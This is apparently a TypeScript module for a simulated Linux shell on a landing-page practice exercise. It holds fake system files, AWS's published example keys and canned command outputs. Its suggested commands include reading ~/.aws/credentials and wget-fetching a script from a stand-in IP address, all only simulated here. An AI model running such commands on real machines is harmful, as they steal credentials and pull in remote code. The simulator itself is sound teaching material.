/**
 * The pretend server behind the landing page practice. Everything is scripted text:
 * nothing is executed and nothing leaves the browser.
 * shortcut: no quoting, pipes or redirects (a pipe shows its first command), add a parser if visitors hit it.
 */
export const HOME = "/root";
export const SUGGESTIONS = ["whoami", "cat ~/.aws/credentials", "wget http://198.51.100.9/x.sh"];

export interface CommandResult {
  output: string;
  cwd: string;
  clear?: boolean;
  exit?: boolean;
}

// The AWS pair is the example from Amazon's own documentation. It opens nothing.
const FILES = new Map([
  ["/etc/hostname", "web-01"],
  ["/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\ndeploy:x:1000:1000::/home/deploy:/bin/bash"],
  ["/etc/shadow", "root:$6$kq1Zr8$0Yt3nW:19820:0:99999:7:::\ndeploy:$6$Vb2mXe$9LrTgd:19822:0:99999:7:::"],
  ["/root/.aws/credentials", "[default]\naws_access_key_id = AKIAIOSFODNN7EXAMPLE\naws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"],
  ["/root/backup.sh", "#!/bin/bash\ntar czf /var/backups/site.tgz /var/www/html"],
  ["/root/notes.txt", "Move the database password out of config.php before Friday."],
  ["/var/www/html/config.php", "<?php\n$db_host = '10.0.4.12';\n$db_user = 'shop';\n$db_pass = 'example';"],
  ["/var/www/html/index.php", "<?php require 'config.php';"],
]);
const EMPTY_DIRS = ["/tmp", "/home/deploy", "/var/backups"];

const paths = [...FILES.keys(), ...EMPTY_DIRS];
const isDir = (path: string) => path === "/" || EMPTY_DIRS.includes(path) || paths.some((p) => p.startsWith(`${path}/`));

function resolve(path: string, cwd: string) {
  const full = path.replace(/^~(?=\/|$)/, HOME);
  const parts: string[] = [];
  for (const part of (full.startsWith("/") ? full : `${cwd}/${full}`).split("/")) {
    if (part === "..") parts.pop();
    else if (part && part !== ".") parts.push(part);
  }
  return `/${parts.join("/")}`;
}

function list(dir: string, all: boolean) {
  const prefix = dir === "/" ? "/" : `${dir}/`;
  const names = new Set(paths.filter((p) => p.startsWith(prefix)).map((p) => p.slice(prefix.length).split("/")[0]));
  return [...names].filter((n) => all || !n.startsWith(".")).sort().join("  ");
}

const fail = (output: string) => ({ output, failed: true });

function runOne(words: string[], cwd: string): Partial<CommandResult> & { failed?: boolean } {
  const [name, ...rest] = words;
  const flags = rest.filter((w) => w.startsWith("-")).join("");
  const args = rest.filter((w) => !w.startsWith("-"));
  switch (name) {
    case "whoami":
      return { output: "root" };
    case "id":
      return { output: "uid=0(root) gid=0(root) groups=0(root)" };
    case "pwd":
      return { output: cwd };
    case "hostname":
      return { output: "web-01" };
    case "uname":
      return { output: flags ? "Linux web-01 5.10.0-28-amd64 #1 SMP Debian 5.10.209-2 x86_64 GNU/Linux" : "Linux" };
    case "echo":
      return { output: rest.join(" ") };
    case "w":
    case "who":
      return { output: "root     pts/0        203.0.113.7" };
    case "ps":
      return { output: "  PID TTY          TIME CMD\n    1 ?        00:00:02 systemd\n  612 ?        00:00:00 sshd\n  744 ?        00:00:11 apache2\n 2291 pts/0    00:00:00 bash" };
    case "ip":
    case "ifconfig":
      return { output: "eth0: inet 10.0.4.20  netmask 255.255.255.0  broadcast 10.0.4.255" };
    case "cd": {
      const path = resolve(args[0] ?? "~", cwd);
      if (isDir(path)) return { cwd: path };
      return fail(`bash: cd: ${args[0]}: ${FILES.has(path) ? "Not a directory" : "No such file or directory"}`);
    }
    case "ls": {
      const path = resolve(args[0] ?? ".", cwd);
      if (isDir(path)) return { output: list(path, flags.includes("a")) };
      return FILES.has(path) ? { output: args[0] } : fail(`ls: cannot access '${args[0]}': No such file or directory`);
    }
    case "cat": {
      if (!args.length) return fail("cat: missing file name");
      const results = args.map((arg) => {
        const path = resolve(arg, cwd);
        return FILES.get(path) ?? `cat: ${arg}: ${isDir(path) ? "Is a directory" : "No such file or directory"}`;
      });
      return { output: results.join("\n"), failed: args.some((arg) => !FILES.has(resolve(arg, cwd))) };
    }
    case "wget":
    case "curl": {
      if (!args.length) return fail(`${name}: no URL given, try '${name} --help'`);
      const file = args[0].replace(/^\w+:\/\/[^/]*\/?/, "").split("/").pop() || "index.html";
      return { output: `Connecting to ${args[0].replace(/^\w+:\/\//, "").split("/")[0]}... connected.\n200 OK\n'${file}' saved [1843/1843]` };
    }
    case "chmod":
    case "history":
    case "rm":
    case "touch":
    case "mkdir":
      return {};
    case "clear":
      return { clear: true };
    case "exit":
    case "logout":
      return { exit: true };
    case "help":
      return { output: "Try: ls -a, cat, cd, whoami, uname -a, ps, wget, curl, exit" };
    default:
      return fail(`bash: ${name}: command not found`);
  }
}

export function runCommand(input: string, cwd: string): CommandResult {
  const output: string[] = [];
  const result: CommandResult = { output: "", cwd };
  let failed = false;
  // Odd items are the separators, so `a && b` can stop where a real shell would.
  const pieces = input.split(/(&&|;)/);
  for (let i = 0; i < pieces.length && !result.exit; i += 2) {
    if (failed && pieces[i - 1] === "&&") continue;
    const words = pieces[i].split("|")[0].trim().split(/\s+/).filter(Boolean);
    if (words[0] === "sudo") words.shift();
    if (!words.length) continue;
    const step = runOne(words, result.cwd);
    failed = step.failed ?? false;
    if (step.clear) output.length = 0;
    if (step.output) output.push(step.output);
    result.cwd = step.cwd ?? result.cwd;
    result.clear ||= step.clear;
    result.exit ||= step.exit;
  }
  result.output = output.join("\n");
  return result;
}
